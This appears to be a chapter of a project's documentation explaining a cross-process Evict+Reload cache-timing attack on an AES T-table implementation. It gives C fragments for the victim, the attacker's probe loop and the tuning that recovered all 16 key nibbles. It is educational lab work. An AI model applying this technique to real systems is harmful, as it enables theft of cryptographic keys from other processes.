# 08 — `phase2_2proc.c` (two-process attack, the real threat model)

**Goal:** the complete Stage 1 attack. A **victim** process holds a secret key the
attacker never reads; a separate **attacker** process recovers all 16 key nibbles by
spying on the shared tables. The key never leaves the victim's memory.

Depends on [01_core_primitives.md](01_core_primitives.md),
[06_aes_ttable.md](06_aes_ttable.md), [07_phase2_attack.md](07_phase2_attack.md), and the
handshake idea from [05_phase1_covert.md](05_phase1_covert.md).

---

## 1. Shared layout

```c
typedef struct {
    volatile uint64_t req, ack;      // request / acknowledge handshake
    volatile int finished;
    volatile uint8_t pt[16];         // attacker-chosen plaintext
    volatile uint8_t truth[16];      // victim writes its key here (for scoring only)
} ctrl_t;

region = mmap(... MAP_SHARED|MAP_ANONYMOUS ...);
ctrl = (ctrl_t*)region;                      // control block in page 0
Te0 = (uint32_t*)((uint8_t*)region + PAGE);  // tables in page 1 (shared!)
Te1=Te0+256; Te2=Te1+256; Te3=Te2+256;
aes_init();                                  // build tables in shared memory BEFORE fork
```

- The `Te` tables live in **shared memory**, so attacker and victim touch the **same
  physical cache lines** — that's what makes cross-process Evict+Reload possible. (Here
  `Te0..Te3` are pointers into the shared region, not arrays.)
- `ctrl` holds the handshake, the chosen plaintext, and `truth` (the key, read only at the
  end to score — the attacker never uses it during the attack).

---

## 2. The victim (child)

```c
if(pid==0){
    pin(CORE);
    uint8_t kv[16]; for(i) kv[i]=rand()&0xFF;   // SECRET key, from child's own seed
    aes_set_key(kv);                            // RK stays in the child's private memory
    for(i) ctrl->truth[i]=kv[i];                // publish only for scoring
    uint64_t a=0;
    for(;;){
        while(ctrl->req==a){ if(ctrl->finished) _exit(0); sched_yield(); }  // wait a request
        a=ctrl->req;
        for(i) in[i]=ctrl->pt[i];
        aes_encrypt(in,out);                    // touches the SHARED tables
        g_sink ^= out[0]^out[7]^out[15];
        ctrl->ack=a;                            // "done"
    }
}
```

- The key `kv[]` is generated in the **child** from its own random seed and loaded into
  `RK` (the child's private copy). The attacker/parent never sees it.
- The victim is a simple server: wait for a request, encrypt `ctrl->pt`, acknowledge.

---

## 3. The attacker (parent) — one measurement

```c
for(int i=0;i<16;i++) ctrl->pt[i]=rand()&0xFF;      // random plaintext
ctrl->pt[j]=(n<<4)|(rand()&0x0F);                   // fix byte j top nibble = n
evict_l1();                                         // evict the watched shared line
ctrl->req = ++rc;                                   // ask victim to encrypt
while(ctrl->ack != rc) sched_yield();               // wait until done
if(time_access(mon) < thresh) hits++;               // reload the watched line
```

Same **Evict → request encrypt → Reload** pattern as the single-process attack, but now
the encryption happens in another process. `req`/`ack` are the same traffic-light idea as
`seq` in the covert channel.

---

## 4. The key engineering lesson (13/16 → 16/16)

A first version used `thrash` (full eviction) with the robust L2-vs-DRAM threshold. It was
correct but reached only **13/16**, and more samples barely helped — because each sample
cost ~21 ms, so enough samples to beat the context-switch noise were unaffordable (~22 min
run).

The fix: switch to the **fast L1 eviction set**. Each sample is ~1000× cheaper, so **8000
samples per nibble** became affordable, and sheer sample count drowned the noise. Also
watch a **middle table line** (line 8) instead of line 0, because the kernel's
context-switch code pollutes the lowest cache sets most.

```c
#define SAMPLES 8000
#define MON_LINE 8
mon = (uint8_t*)tables[j&3] + MON_LINE*64;      // watch line 8
rec[j] = MON_LINE ^ best;                        // recover: 8 ^ winning nibble
```

**Result:** **16/16 nibbles across the process boundary in 58 s.**

> General lesson: for a noisy channel, a **cheap-but-noisy** probe that allows millions of
> samples beats an **expensive-but-clean** probe that allows only thousands.

---

## 5. Why this is the real threat model

The victim is a separate program; the attacker has no access to its memory — only to the
shared tables' cache state. Recovering the key under those conditions is a genuine
side-channel attack, not a covert channel (the victim is innocent).

**Say this:** *"The victim process holds the key and only encrypts on request; the attacker
process evicts and times lines of the shared lookup tables. With the key confined to the
victim, I recovered all 16 nibbles. The breakthrough was using a cheap eviction set so I
could take enough samples to beat the extra noise a context switch adds."*

Back to the map: [ARCHITECTURE.md](ARCHITECTURE.md). Next stage (future work): the same
attack between *different cores*, which share only the L2.
